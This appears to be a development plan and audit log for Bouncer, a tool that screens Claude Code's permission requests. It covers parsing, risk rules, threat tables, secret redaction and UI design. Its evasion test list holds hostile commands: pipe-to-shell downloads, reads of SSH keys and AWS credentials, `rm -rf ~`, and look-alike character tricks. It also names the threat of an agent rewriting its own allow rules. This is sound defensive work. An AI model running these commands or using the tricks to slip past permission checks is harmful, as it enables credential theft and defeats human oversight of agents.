How ours complements Claude Code's own rules:

- Claude Code's `permissions.allow` / `ask` / `deny` (in `settings.json`) run
  first; deny always wins (hook "allow" can't bypass it since 2.1.77). Only
  what Claude Code would ask about reaches `PermissionRequest`, so Bouncer's
  rules only ever answer those. `PreToolUse` stays observe-only.
- Claude Code rules are tool patterns (`Bash(npm run test:*)`, `Read(./src/**)`).
  Ours add what they can't: a real parse of compound commands, path
  resolution (symlinks, `..`, `~`), risk reasons, and a preview before a rule
  is added. Nothing is ever auto-denied.
- Paused, or any error: nothing is answered (terminal asks), as before.

Rule file (`rules.toml`, `toml` 1.1.6 approved by Charan; already in
`Cargo.lock` via tauri-build; parse-only, no serde):

- Windows `%APPDATA%\Bouncer\rules.toml`; macOS
  `~/Library/Application Support/Bouncer/rules.toml` (the socket's `0700`
  folder). Written with defaults on first start; `mode = "observe"`.
- Format: `mode = "observe" | "auto"` and `[[allow]]` tables, each with exactly
  one of `command = "cargo test"` (word prefix) or `tool = "Read"` (Read,
  Edit, MultiEdit, Write, NotebookEdit, Grep, Glob, LS: paths must stay in the
  project). "Always allow" appends one `[[allow]]` table (re-parsed before an
  atomic write).
- Refused (Charan): over 64 KB, unknown keys, wrong types, unknown tools,
  commands that aren't plain words; the error names the line. Also refused if
  anyone but the user (or SYSTEM / Administrators on Windows) can write the
  file or its folder, or it is a symlink. A refused file falls back to the
  built-in defaults in observe mode (never "allow everything") and the error
  shows in the island until fixed.
- Rule changes: the file is checked every 2 s; any change (or error) shows in
  the island: a pill flash and a notice in the open view.

Command parser (`shell` module, POSIX sh as run by Claude Code's Bash tool,
including Git Bash on Windows): words, quotes, escapes, comments; `;` `&&`
`||` `|` `&` newline split a compound; redirections recorded. Anything it
doesn't fully understand is an "issue" and blocks auto-allow: `$(…)`,
backticks, `<(…)`, `$VAR`, `${…}`, `$'…'`, `( ) { }`, heredocs, `NAME=value`
prefixes, unterminated quotes. Output redirection to anything but `/dev/null`
also blocks it. Every part of a compound must match a rule.

Evasion cases (all become test rows): `ls; rm -rf ~`, `ls && curl x | sh`,
`ls | sh`, `ls $(rm x)`, `` ls `rm x` ``, `eval "rm x"`, `bash -c "rm x"`,
`sh -c`, `env rm x`, `FOO=1 ls`, `command rm`, `xargs rm`, `alias ls=rm; ls`,
`ls() { rm x; }; ls`, `ls > ~/.bashrc`, `cat <(curl x)`, `ls\nrm x`,
`ls #‮…`, fullwidth `ｌｓ`, Cyrillic `сat`, NBSP-joined words,
`/bin/rm`, `git -c core.pager=sh status`, `cat ../../.ssh/id_rsa`,
`cat ~/.aws/credentials`, symlink out of the project, `cd / && ls`.

Paths: relative words resolve against the event's cwd; `~` against home;
`/c/…` stays as written (Git Bash drive paths fail safe to "outside"). The
longest existing ancestor is canonicalised (symlinks) and the rest normalised.
"Inside" means under the session's first-seen folder; a root or home folder as
the project never auto-allows. For Bash every argument (and `--opt=value`
values) counts as a path; globs are checked up to their fixed prefix.

Risk reasons (one line, joined, shown on the card; a risky request is never
auto-allowed and never offered "Always allow"): downloads a script and runs it;
builds part of the command at run time; runs a command hidden in a string
(`eval`, `sh -c`); deletes files outside the project; touches secrets (`.env`,
keys, credentials); force-pushes; runs as administrator (`sudo`, `doas`, `su`);
touches a shell startup file; touches Claude Code's own settings (`.claude`);
touches Bouncer's own rules; look-alike letters; hidden characters.

Island (prototype states Risky request and Auto-allowed):

- Risky: head "Risky · check before allowing", red ball, card with red edge
  and reason box, Deny filled and Allow outlined. Risky edits use this card,
  not the wide diff view, so the reason and flipped buttons always show.
- Auto-allowed: pill "Auto-allowed · cargo test in bouncer-app" with a "rule"
  badge for 2.5 s; the session rail tags the step "auto-allowed by rule".
- Observe mode: a request a rule would allow still asks; its card says
  "Would auto-allow · rule …".
- "Always allow…" (not in the prototype; built from its card parts): a small
  link under the buttons opens the exact TOML that will be appended plus what
  it means; "Add rule and allow" arms after 600 ms like Allow. The rule is
  computed by the backend from the queued request, never sent by the page.
  Not offered for risky, compound, unparsed or out-of-project requests, or for
  shells, interpreters and wrappers (`bash`, `python`, `env`, `sudo`, `rm`, …).
- New command `always(id)` (manifest + capability).

Request IDs: 128 bits from `getrandom` 0.4 (already in the tree via
`tauri-utils` → `uuid`), replacing the `RandomState` hashes. If the OS RNG
fails, the request isn't queued (terminal asks).

Phase 3 threats:

| Threat | Fix |
| --- | --- |
| Compound command smuggles a dangerous part | Every part must match; any parse issue → ask |
| Substitution / eval / `sh -c` / process substitution | Parse issue (ask) + risk reason |
| Env and alias tricks (`FOO=x cmd`, `env`, `alias`, functions) | Assignment and grouping are issues; wrappers match no default rule |
| Look-alike or invisible characters | Words compared exactly; risk reasons for mixed scripts and hidden characters |
| Path escape (`..`, `~`, absolute, symlink) | Resolved and canonicalised; outside the project → ask |
| Agent edits `rules.toml` to allow itself | Path is outside the project (ask) and flagged "touches Bouncer's own rules"; every change shows in the island |
| Rules file writable by another user | Owner / mode (macOS) or owner / DACL (Windows) checked; refused → defaults, observe |
| Broken or huge rules file | 64 KB cap; strict keys and types with line numbers; defaults in observe mode |
| Over-broad "Always allow" | Exact rule previewed; never for risky / compound / shells and wrappers; arms after 600 ms |
| Page forges a rule | `always(id)` takes only a live request ID; the backend builds the rule |
| Predictable request IDs | OS RNG via `getrandom` |
| Auto-allow while paused | Paused answers nothing, rules included |

Phase 3 is done when:

- [x] `rules.toml` created with defaults in observe mode; strict loading with
      line-numbered errors, 64 KB cap, refused when others can write; errors fall
      back to defaults (observe) and show in the island (tests for each)
- [x] Parser + compound handling; unparseable → ask
- [x] Paths resolved (symlink, `..`, `~`); outside the project → ask
- [x] Risk reasons shown on the Risky card (prototype); never auto-allowed
- [x] Auto mode auto-allows with the Auto-allowed pill (prototype) and a rail tag
- [x] "Always allow" previews the exact rule; backend builds it
- [x] Rule changes shown in the island
- [x] Request IDs from `getrandom`
- [x] 150+ case table incl. every evasion example; fuzz: no panic, no auto-allow
      of metacharacters
- [x] Manual: a playground session in auto mode auto-allows `git status`-style
      requests and flags a risky one (`cargo check` auto-allowed; `curl | sh`
      flagged and denied)
- [x] fmt, clippy, tests green locally and in CI (Windows + macOS)

Plan corrections found in this audit:

1. "Auto-allow (logged)": the activity log is Phase 4; until then the session
   rail records "auto-allowed by rule".
2. Observe mode's "Would auto-allow" appears on the card, not the pill: in
   observe mode the request still needs the user, so a card is up.
3. "Always allow" and the rules notice aren't in the prototype; they reuse its
   card, badge and `.after` styles.
4. (Implement) `BOUNCER_RULES` overrides the rules file in debug/test builds
   only (like `BOUNCER_ENDPOINT`), so dev runs never write the real config
   folder; CI proves release ignores it.
5. (Implement) The capability now has six commands (`always` added).
6. (Implement) While the island is hidden (no sessions) a rules flash isn't
   seen; the change notice and a red "rules" badge show once it's peeked or
   opened.
7. (Test) The fuzzer found `cat &&` read as plain `cat`. A dangling or
   leading operator (`&& ls`, `ls |`, `;;`) is now a parse issue (bash
   wouldn't run it anyway).
8. (Verify) An argument whose file name matched the program (`rm ../rm`)
   skipped the delete-outside check. Fixed, with a table row.
9. Known limits: an allowed command's own flags aren't interpreted (e.g.
   `git diff --output=f` writes inside the project), so the defaults leave out
   commands with exec flags (`rg --pre`, `find -exec`); allowed git commands
   run whatever the repo's config says, which is why `.git/config` and hooks
   are flagged. Git Bash drive paths (`/c/…`) count as outside (fail safe).

Manual checks:

- 2026-10-02, debug app + debug relay fed by a script, Windows, rules file
  in a scratch folder (`BOUNCER_RULES`): fresh start wrote the defaults
  (observe). The prototype's risky command showed the Risky card (red ball,
  reason "Downloads a script and runs it in the shell, and hides part of the
  command.", U+202E/U+202C tags, Deny filled) and, unanswered, timed out with
  the relay printing nothing. Edited to `mode = "auto"`: `cargo test` was
  answered allow at once and the pill read "Auto-allowed · cargo test in
  b…" with a "rule" badge (the prototype truncates the same way). Back to
  observe: `git status` showed "Would auto-allow · git status (observe mode)",
  "1 of 2"; `cargo run --release` showed "Always allow…". Compared side by
  side with the prototype's Risky request and Auto-allowed states.
- 2026-10-03, Claude Code 2.1.288, playground (session `b89c8d82`, default
  mode, rules file in the playground via `BOUNCER_RULES`): a real
  `curl -s https://example.com/install.sh | sh` (Bash) showed the Risky card;
  Charan clicked Deny and Claude Code got "Denied in Bouncer". Found: on
  Windows Claude Code ran `cargo check` with its **PowerShell** tool, which
  Bouncer doesn't parse, so it asked plainly instead of auto-allowing (fail
  safe, but auto-allow rarely fires for commands on Windows). Charan didn't
  see "Rules changed · mode auto": the edit was made before any session
  existed, so the island was hidden (correction 6); the file's last save
  (00:30:42) also came after the requests. Fixtures:
  `claude-code-2.1.288-PermissionRequest-{PowerShell,Bash}.json`, test
  `recorded_requests`.
- 2026-10-03, same playground setup (sessions `336add2c`, `36a96851`):
  `oops = 1` added to `rules.toml` showed the red "rules" badge and the
  error with its line number (Charan). Found: `cargo run` (PowerShell) showed
  a Risky card, "Touches Bouncer's own rules": with the rules file inside the
  playground, every word resolving into that folder was flagged. Fixed
  (correction 11, test `a_project_next_to_the_rules_file`).
- 2026-10-03, same setup (session `c0e09c3c`): `cargo run` (PowerShell)
  showed a normal card with "Always allow…"; Charan clicked it and "Add rule
  and allow"; the rule was appended (01:09:27) and the request allowed in the
  same second. This ran before rules became exact and project-scoped
  (correction 12); the new format was checked in tests and in a browser
  harness of the island page (preview, 600 ms arm, toast). Found: Claude
  Code's `AskUserQuestion` sends a `PermissionRequest`, so Bouncer showed
  Allow/Deny for a question (correction 13).
- 2026-10-03, same setup (session `899e0aa5`, auto mode): a real PowerShell
  `cargo check` was auto-allowed by the default rule (request 02:03:32.9,
  command finished 02:03:34.8, no "waiting for you" notification). The next
  request, `cargo check --manifest-path "<sibling folder>"` (quotes, outside
  the project), got a card as it should.

Plan corrections after the playground check:

10. PowerShell (Charan): Claude Code on Windows runs commands with its
    PowerShell tool. A PowerShell command can be auto-allowed only if it is
    ASCII letters, digits, space and `. \ / : - _` alone; anything with
    `$ ' " ; | & { } ( ) [ ] < > @ % ! # , =` or a backtick (or tabs, newlines,
    non-ASCII) asks. The program matches existing `command` rules ignoring
    case (the rest of the words exactly), so `iex`, `rm`, `del`,
    `Start-Process` and the like are never auto-allowed or offered. Every
    risk check runs on a rough reading of any PowerShell command (`iwr | iex`,
    `Remove-Item` outside, `-Verb RunAs`, `iex` / `-Command` strings, `$(`).
    Case table (91 rows incl. each character and alias) and fuzz.
11. "Touches Bouncer's own rules" means the rules file itself or its whole
    folder (delete, replace), not other files that sit beside it.
12. "Always allow" is exactly this command (or this one file) in this
    project (Charan, matching prototype v0.4: "Only this exact command in
    this project"). New optional keys: `exact = true`, `path` (tool rules,
    one file), `project`; both paths stored and compared fully resolved
    (symlinks, `..`), ignoring case on Windows. Hand-written prefix rules and
    the defaults are unchanged. The card follows prototype v0.4: a dashed
    full-width "Always allow…" button, a preview of the exact TOML, Cancel /
    "Add rule and allow" (arms after 600 ms), never on risky cards. The wide
    "Approve an edit" view has none, as in the prototype. In auto mode the
    "Rule added" message is followed by the Auto-allowed pill for 2.5 s, as
    the prototype; in observe mode it isn't (nothing is auto-allowed there).
13. `AskUserQuestion` and `ExitPlanMode` (Charan): never a card, never an
    answer; Claude Code asks in the terminal. The session shows "Needs you ·
    question in the terminal" (row and pill) until the tool runs.
    **Changed by c2 (Charan, 2026-10-14):** they get a card of their own
    (pick options / Approve plan or Keep planning), answered only by a
    click; the terminal still asks meanwhile, and whichever answers first
    wins. Paused, a shape Bouncer doesn't accept, free text: "question in
    the terminal" as before. See "c2" under the roadmap.
14. (CI) Windows writes the built-in Administrator account's SID as `LA` in
    a security descriptor; the GitHub runner is that account, so its own
    rules file was refused. `LA` now counts as the user when the user's SID
    ends in `-500`. PowerShell table rows with drive paths run on Windows
    only.
15. (CI) Windows short (8.3) paths like `C:\Users\RUNNER~1\…` contain `~`,
    so a PowerShell command naming one always asks (fail safe; Claude Code
    normally sends long paths). A test covers it. Also fixed: a test that sent
    two requests at once and assumed their order (raced on CI).

## Phase 4 — Activity log and away summary (~1 week)

- **Audit:** exact stored fields; secret patterns (API keys, tokens, URL passwords,
  private keys, `.env` values).
- **Implement:** JSON Lines day files in the app data folder, owner-only (was SQLite;
  changed by Charan in the audit); redaction before write; never
  store outputs or file contents; 30-day retention + "Wipe history"; away summary
  after 10+ idle minutes (files changed, commands, auto-allowed vs asked, where it got
  stuck, time; token cost only if hook data has it).
- **Test:** redaction fixture of fake secrets; retention; summary of a recorded
  30-minute session.
- **Verify:** nothing leaves the machine; no fake secret anywhere on disk after tests.
- Commits: `feat(log): local event store` → `feat(log): secret redaction` →
  `feat(log): retention and wipe` → `feat(ui): away summary card` → `test(log): redaction and summary fixtures`

### Phase 4 audit (2026-10-03)

Sources: Phase 1–3 notes, `approvals.rs` (the desk), the recorded hook
fixtures (2.1.143 / 2.1.287 / 2.1.288), `design/prototype/bouncer-island.html`
(state "Away summary" and its notes).

Storage (Charan, 2026-10-03): **JSON Lines, std + `serde_json`, no new
dependency**, replacing SQLite (CLAUDE.md updated):

- One file per UTC day, `history/activity-YYYY-MM-DD.jsonl`, in the folder
  holding `rules.toml` (`%APPDATA%\Bouncer`, `~/Library/Application
  Support/Bouncer`; in dev runs next to `BOUNCER_RULES`, so dev never writes
  the real folder). Folder `0700`, files `0600` on macOS; on Windows they
  inherit `%APPDATA%`'s user-only list.
- Before writing a day file, the rules file's owner check runs on the file
  and its folder (owner + mode / owner + DACL, no links). Refused → nothing
  is written that day and the island shows a quiet note.
- One event per line, written with one `write_all` in append mode. A
  half-written last line (crash) is skipped on read, as is any line that
  doesn't parse.
- 10 MB cap per day file: once a line wouldn't fit, logging stops for that
  day and the island shows a quiet note. The disk can't fill from us.
- Only the app writes the log. The relay never touches it.
- Retention: day files older than 30 days are deleted at start and when the
  day changes. "Wipe history" (tray) deletes every day file and the summary.

Stored fields, exactly (anything else is never written):

| Field | What | Notes |
| --- | --- | --- |
| `t` | time, ms since 1970 | |
| `session` | Claude Code's session ID | |
| `project` | the session's folder (`cwd`) | redacted |
| `kind` | hook name (`PreToolUse`, `PostToolUse`, `PermissionRequest`, `Stop`, …) or `Answer` | |
| `tool` | tool name | |
| `label` | the session-list step, e.g. `Running cargo test`, `Editing main.rs` | first line only, redacted, then cut to 200 characters |
| `file` | full path, edit tools only (Edit, MultiEdit, Write, NotebookEdit) | redacted, cut to 1,000 |
| `how` | `Answer` only: `auto-allowed by rule`, `you allowed`, `you denied`, `asked in terminal` | |

Never stored: tool outputs (the relay already drops `tool_response`), file
contents and edit strings (`content`, `old_string`, `new_string`), the rest of
a command after its first line, prompts (`UserPromptSubmit` logs only its
kind), notification text, assistant messages, transcript paths, URLs and
search patterns (their steps are "Browsing the web" / "Searching").

Secret patterns (redacted to `[redacted]` before anything reaches disk; the
whole command is redacted before its first line is taken and cut, so a cut
can't leave part of a secret behind):

1. Private key blocks: `-----BEGIN … PRIVATE KEY-----` to its `END` line (or
   the end of the text).
2. Passwords in URLs: `scheme://user:password@host` → `scheme://user:[redacted]@host`.
3. Known token prefixes: `sk-` (OpenAI, Anthropic `sk-ant-`), `sk_live_`,
   `sk_test_`, `rk_live_`, `whsec_` (Stripe), `ghp_` `gho_` `ghu_` `ghs_`
   `ghr_` `github_pat_` (GitHub), `glpat-` (GitLab), `xoxb-` `xoxp-` `xoxa-`
   `xoxr-` `xoxs-` (Slack), `AKIA` / `ASIA` (AWS key IDs), `AIza` (Google),
   `hf_`, `npm_`, `pypi-`, `eyJ` (JWT parts), followed by 8+ token characters.
4. Secret-named assignments: `NAME=value`, `--name=value`, and a word after
   `--name` / `name:` (a flag or a header), where the name contains `pass`,
   `pwd`, `secret`, `token`, `key`, `auth`, `credential` or `cookie` (any
   case). `.env` lines (`OPENAI_API_KEY=…`) are this case; `.env` files'
   contents are never stored at all.
5. The word after `Bearer` / `Basic` (HTTP auth headers).
6. Anything else that looks like a key: a run of 32+ letters, digits, `_`
   `+` `=` with both letters and digits (AWS secret keys, hex tokens, JWT
   signatures). Git hashes get caught too; over-redacting a local log is fine.

Away summary (prototype state "Away summary"):

- "Away" is OS input idle time: `GetLastInputInfo` on Windows (two
  `windows-sys` features on the crate we already use), `CGEventSourceSeconds
  SinceLastEventType` from CoreGraphics on macOS (system framework, no crate).
  Checked every 2 s on the existing rules-watch thread. Idle 10+ minutes then
  input again = "came back".
- On return the summary is built from the day files for the idle span and the
  island opens on it, only if anything was logged in that span. A card that
  is waiting still comes first.
- Head: idle ball, "While you were away", "· N min". Four stats (18 px, 600,
  tabular): **files changed** (distinct paths of edit tools' `PostToolUse`),
  **commands** (`PreToolUse` of Bash / PowerShell), **auto-allowed** (tool
  calls that didn't need you: `PreToolUse` minus "asked you"), **asked you**
  (`PermissionRequest`s not answered by a rule, questions included). Then
  "**Stuck N min** in <folder>, waiting on <command or step>": the longest wait
  on the user, from a request until it was answered on the card, or else
  until that session's next hook event (the terminal prompt was answered; not
  counting `Notification`), or now; shown at 1 min or more. Then the session rows.
- × closes it (the existing `expand(false)`; the backend drops the summary).
  No new command.
- Token cost: no hook event carries usage or cost (checked every recorded
  fixture; only the transcript has it, which we never read), so it's left out.
- `BOUNCER_AWAY_SECS` shortens the 10 minutes in debug builds only, for the
  manual check.

Idle sessions (Phase 2 correction 7): a session with no event for **30 min**
is dropped from the list, unless it's waiting on the user ("needs you" / "asks
in terminal"), which stays **4 h** so the away summary can still point at it;
a session with a card in the queue is never dropped. Any later event brings it
back as a new row. Checked on the same 2 s tick.

Phase 4 threats:

| Threat | Fix |
| --- | --- |
| Secrets written to disk | Redacted before write (six pattern families); only first command lines and paths kept; never contents, outputs or prompts |
| A cut secret slips past the patterns | Redact the whole text first, then take the first line and cut |
| Another account reads or plants history | Owner-only folder and files; owner check before writing; links refused |
| Log fills the disk | 10 MB per day file, then stops for the day with a note; 30-day retention |
| Corrupt or half-written file breaks the summary | Bad lines skipped; reads never fail the app |
| Hostile text in the summary | Backend `visible()` + `textContent` only, as every other agent string |
| History leaves the machine | No network code; no new dependency; the relay never reads it |
| Wipe leaves data behind | Plain files deleted (no database free pages or journals) |
| Away summary hides a waiting request | Cards render first; summary only when the queue is empty |
| Dead sessions stay forever | 30 min / 4 h expiry; queued sessions kept |

Phase 4 is done when:

- [x] Day files written owner-only, refused if others can write; one event per
      line; bad lines skipped; 10 MB cap with a note in the island
- [x] Redaction of all six families, before write (fake-secret fixture; no
      fake secret in any log file the tests write)
- [x] 30-day retention and "Wipe history" (tray)
- [x] Away summary matching the prototype's "Away summary" state, from the
      log, after 10+ idle minutes
- [x] Summary of a 30-minute session fixture gives the expected numbers
- [x] Idle sessions drop off (30 min; 4 h when waiting on the user)
- [x] Manual: away summary in the real island after an idle span, next to the
      prototype; wipe; log file contents read by hand for secrets
- [x] fmt, clippy, tests green locally and in CI (Windows + macOS)

Plan corrections found in this audit:

1. Storage is JSON Lines, not SQLite (Charan).
2. Token cost isn't in any hook payload; not shown.
3. "Auto-allowed" in the summary counts every tool call that didn't need the
   user (Claude Code's own rules or Bouncer's), as the prototype's numbers
   imply (26 auto-allowed of 31 commands, 3 asked).
4. Day files are per UTC day (std has no time zones); retention counts UTC days.
5. (Implement) "Stuck" ends when the user answers the card; only a request
   that went to the terminal waits until the session's next hook event (else
   a command's run time after "Allow" counted as being stuck).
6. (Implement) Retention runs when a day file is first opened (the first
   event after start or after midnight UTC), not on a timer.
7. (Test) `activity::read` looped over every day in the asked span; a test
   asking for "everything" hung. It now reads at most the last 31 days (older
   files are deleted anyway), with a test.
8. (Test, Charan) Local test runs: the two fuzz tests were 21 of the 30 s.
   They run 500 rounds in a debug build and 5,000 in release or with
   `BOUNCER_FUZZ_ITERS` (CI sets 5,000). CI's check job is capped at 30 min.
9. (Verify) Scanning the test log files on disk for the fake secrets found
   the end of one: a secret with `/` inside a Write path left its last chunk
   in the step label ("Editing <file name>"). Paths are now redacted before
   the label is made, and the test checks every 8+ character piece of each
   secret, not just the whole. A rescan after a fresh run found none.
10. (Verify) Gitleaks flagged two fake test strings typed literally (a
    private key header, a Basic auth header). They're built at run time now
    and the fix was folded into the redaction commit, so the branch history
    has no scanner hits.
11. (Verify, Charan) `BOUNCER_AWAY_SECS` is read in debug builds only; a test
    proves it and CI runs it in release, like `BOUNCER_ENDPOINT` / `BOUNCER_RULES`.
12. (After merge, Charan) Known limit: Claude Code sends **no hook event**
    when a request is answered No in its own terminal prompt: no
    `PostToolUseFailure`, no `Stop`, no `Notification` (playground test,
    Claude Code 2.1.288, session `b1ce8275`: `PreToolUse` and
    `PermissionRequest` at 15:00:55, then nothing for 4 minutes;
    `PostToolUseFailure` was subscribed for the test and removed after).
    Bouncer can't tell a No from a prompt still waiting, so a session left
    "asks in terminal" with no new event for 2 minutes shows "Waiting in
    terminal" (row and rail, no spinner) until its next event, or drops off
    after 4 h. Fixture `crates/core/tests/fixtures/claude-code-2.1.288-denied-in-terminal.jsonl`.
13. (After merge, Charan) Three more redacted forms, each in the fake-secret
    table: a login after `-u` / `--user` (or glued, `-uuser:pass`,
    `--user=user:pass`) keeps the user and hides what follows the colon;
    anything glued onto `-p` (`mysql -pSECRET`; option clusters like
    `-pthread` get hidden too); and JSON written as one word, where a
    secret-named key's value is hidden (`{"token":"x"}`, `{"api_key":1}`).

Manual checks (2026-10-03, Charan, Windows, Claude Code 2.1.288, playground
session `7931c6f2`, debug app with `BOUNCER_RULES` in the playground and
`BOUNCER_AWAY_SECS=60`):

- Away summary, `acceptEdits` session writing three files and running
  `echo`: after 90 s hands off, moving the mouse opened "While you were
  away" with 3 files changed, 1 command, 4 auto-allowed, 0 asked you, no
  stuck line, the playground row. Pass.
- × closed it; a later idle span with nothing logged opened nothing. Pass.
- Stuck, `default` session: `hostname` never asked. Claude Code 2.1.288 ran
  it as a read-only command with no `PermissionRequest` (recorded events
  191–194), so Bouncer had nothing to show and counted it auto-allowed
  (correct; read-only commands no longer reach Bouncer). Redone with
  `mkdir away-stuck`: card, left alone until it went to the terminal; on
  return "While you were away · 2 min", 0 / 1 / 0 / 1 and "Stuck 2 min in
  bouncer-playground, waiting on mkdir away-stuck", row "Asking in the
  terminal". Matches the prototype's Away summary. Pass.
- Day file and secrets: `echo DB_PASSWORD=letmein123
  https://user:hunter2pass@example.com` was logged as `DB_PASSWORD=[redacted]`
  and `user:[redacted]@example.com`; `Select-String` for both secrets found
  nothing; `icacls` on `history` lists only SYSTEM, Administrators and the
  user. Pass.
- Tray "Wipe history": pill "History wiped · the activity log is empty"
  with a "log" badge; no day file left; the next prompt started a new file
  (4 lines, all after the wipe). Pass.
- Not by hand: a session closed without `SessionEnd` dropping off after
  30 min (covered by `quiet_sessions_drop_off`).

> **Scope change (Charan, 2026-10-02):** after the security core (Phases 2–4),
> Phases 5–8 add the character, chat, file drop and music; packaging moves to
> Phase 9. The pitch stays "a security guard for coding agents, with
> personality". **None of Phases 5–9 starts until Phase 4 is merged.** Each
> phase's threats and "done when" below are a first draft; its Audit refines
> them before any code.

## Phase 5 — Character (~2 weeks)

- **Audit:** sketch a pose per state (idle, working, needs you, risky, done,
  paused, away); motion, CPU and sound budget; how eye tracking gets the cursor
  (inside the island only, or a backend cursor feed, and what that costs at
  idle); carry over the old Phase 5 items: settings screen, reduced motion,
  accessibility, keyboard access to the island (Phase 2 made it non-focusable).
- **Implement:** bouncing ball in SVG driven from JS (Charan, 2026-10-03; was a
  2D canvas), no image files: real physics bounce
  (gravity, squash and stretch); eyes that follow the cursor; blinking; squish on
  click; dizzy after repeated clicks; a pose per state (blocks the door when risky,
  hops when done); a launch greeting; Web Audio generated sounds; settings screen
  (sound, observe/auto-allow, rules file, hooks install/uninstall, wipe history);
  pause when hidden; honour OS reduced motion.
- **Observe / auto switch in the island** (Charan, 2026-10-03; Phase 5 with the
  settings screen): one switch shows the current mode. Turning auto on asks for
  confirmation first (what auto means, that risky requests still ask);
  turning it off doesn't. Bouncer writes `mode` into `rules.toml` itself: a
  new backend command, never the page sending file text; the same checked,
  atomic write as "Always allow", and the change shows in the island like
  any other.
- **Test:** each pose renders; physics stays stable at any frame rate; mute works;
  reduced motion stops bounce and tracking; keyboard-only settings; screen reader order.
- **Verify:** contrast ≥ 4.5:1; idle CPU ~0% (no animation frames while nothing
  moves); animations never cover or delay the approval card; `CREDITS.md`
  complete; nothing copied from Coucou.

| Threat | Fix |
| --- | --- |
| Animation hides or delays an approval | Card renders above the character; arm delay counts from the card, not the animation |
| Clicks on the character land on Allow | Character and approval buttons never overlap; squish/dizzy clicks stop at the character |
| Idle CPU / battery drain | Animation loop stops when idle or hidden; cursor feed throttled or window-local |
| Motion sickness | OS reduced motion honoured; setting to turn motion off |

Phase 5 is done when:

- [ ] Every state has a pose; bounce, eyes, blink, squish, dizzy, greeting work
- [ ] Generated sounds with mute; reduced motion honoured
- [ ] Settings screen, keyboard access and screen reader order checked by hand
- [ ] Idle CPU ~0%; approval card never covered
- [ ] fmt, clippy, tests green locally and in CI

Split (Charan, 2026-10-03): **5a** the character (physics, eyes, blink, poses,
greeting, reduced motion, idle CPU ~0%), plus a `redact.rs` fix; **5b** sounds,
the settings screen, the observe/auto switch, keyboard access and screen
reader order. Each is its own PR with all four stages; 5b starts after 5a is
merged. Rule for both (Charan): animations never cover, move or delay an
approval card, and never take focus from it.

### Phase 5a audit (2026-10-03)

Sources: `design/prototype/bouncer-island.html` ("Meet Bouncer", the ball
CSS, Build spec "Motion" and rule 10), `src/ball.ts`, `src/main.ts`,
`src/styles.css`, `crates/app/src/main.rs`, `crates/core/src/redact.rs`,
tauri 2.12.1 / tao 0.37.1 sources (cursor position).

What exists today:

- `ball.ts` builds the prototype's SVG element by element (no image, no
  `innerHTML`); five of the seven moods (idle, working, needs, risky,
  paused) are CSS keyframes copied from the prototype. **done** and
  **dance** are missing.
- Every view push rebuilds the island (`replaceChildren`), so each ball is
  a new node and its CSS animation restarts on every update (a visible
  hiccup today). 5a keeps the character's state (position, velocity, look,
  mood) in its own module; a rebuilt node picks it up where it was.
- Reduced motion: one CSS rule turns every animation off. JS motion has to
  check `matchMedia("(prefers-reduced-motion: reduce)")` itself and follow
  its `change` event.

Decisions (Charan, 2026-10-03):

1. **SVG, not a 2D canvas.** The prototype is SVG; keeping it gives the same
   shapes and colors exactly, stays crisp at 26 and 72 px, and needs no
   image. JS drives only `transform` on the SVG's own groups.
2. **The shades are the eyes.** A bouncer at a door wears shades, so there
   are no pupils. Looking: the face (shades, glint, mouth) shifts up to 1.5
   units (of 32) toward the cursor, the glint a little further. Blinking:
   the shades dip (`scaleY` 1 → 0.2 → 1, 140 ms).
3. **Breathe, then settle.** Idle breathes for about 10 s after any
   activity, then holds still (in WebView2 a CSS transform on an SVG child
   restyles and repaints on the main thread every frame). While idle it
   blinks every 8–12 s from one timer, not a loop. Working / needs / risky /
   done animate while they last. Reduced motion: no breathing, no blink.
4. **Cursor from the page's own mouse events only**, while the cursor is
   over the island. No backend feed, no OS polling, no new command. When
   the cursor leaves, the face eases back to centre. Idle cost: 0.
   (Weighed and not taken: tauri's own `AppHandle::cursor_position()`, no
   new dependency, 15 polls/s as main-loop messages while a ball shows, so
   he could look anywhere on screen.)
5. **Done and dance.** Done: a session going working → idle (its `Stop`)
   cheers twice (2.4 s), then idle. Dance is drawn now (sheet parity) but
   nothing triggers it until Phase 8.
6. **Keyboard access and screen reader order move to 5b**: making the
   island focusable touches "Allow is never the default focus, Enter never
   approves"; it goes in with the settings screen that needs it.
   5b also adds **Size** to the settings screen (Charan): Small (100%) /
   Medium (default) / Large, stored in Bouncer's own settings and applied
   at once (later lowered to 100 / 112 / 125%, 5b decision 6).
7. **Island scale and a quieter greeting** (Charan, after the hand check):
   the whole island (pill, Bouncer, session list, cards, text) is drawn at
   one scale, 125% by default, so the prototype's proportions never change
   (pill 360 × 45, open width 500, Bouncer ~33 px). It multiplies with
   Windows display scaling. If a shape would pass 40% of its screen's width
   it is drawn smaller, never under 100% (on a 1366-wide screen the 720-wide
   session detail stays at 100%). Prototype Build spec first (v0.6). This
   replaced a pill-only enlargement (336 × 42) tried the same day. The
   greeting is just Bouncer, centred, no words: he drops in and bounces
   three times, settled in 2.0 s (shown 2.5 s); never over a card, and none
   at all with reduced motion.

Motion design:

- `physics.ts`, no DOM: fixed 1/240 s steps with an accumulator, frame time
  clamped to 50 ms. Gravity and launch speed come from the spec (9-unit
  apex, 900 ms jump); squash 1.14 on landing, stretch 1.12 on take-off,
  spring back. Tests: same apex (± 0.2) at 30 / 60 / 144 / 240 Hz and with
  jittered frame times; energy never grows; it comes to rest.
- One `requestAnimationFrame` loop for all live balls; it runs only while
  something moves and stops when everything settles, when the island is the
  hidden strip, or when `document.hidden`.
- Poses (from the sheet): idle breathes, working jumps (physics), needs you
  hops with the orange "!", risky turns red, flat mouth, puffs up ("blocks
  the door"), done cheers, paused greys out and sleeps (static, "z"), music
  dances.
- Squish on click: a click on the ball squashes it (1.25, spring back) and
  goes no further (doesn't open the island). Four clicks within 2 s: dizzy
  (1.5 s wobble, shades tilted). Pointer handlers sit on the ball's SVG only.
- Greeting at launch: the ball drops in and bounces three times (~1.6 s) in
  the pill ("Bouncer · at the door"), then the normal state (the hidden strip
  if there are no sessions), riding the same path as the wake-strip peek.
  Reduced motion: the words only.

Threats (5a):

| Threat | Fix |
| --- | --- |
| Animation covers, moves or delays a card | Card rendering never waits on the character; motion is `transform` on SVG groups only (no layout change), upward / sideways by at most 16% of the ball; a card cancels the greeting, done and dizzy at once |
| Arm delay shortened or reset by animation | Arm counts from the card's arrival (`front.since`), unchanged; the character never calls `render()` |
| Character steals focus from a card | The window stays non-focusable; the ball has no `tabindex`, isn't a button; nothing calls `focus()` |
| Click on the character lands on Allow | Ball and buttons never overlap; ball clicks stop at the SVG |
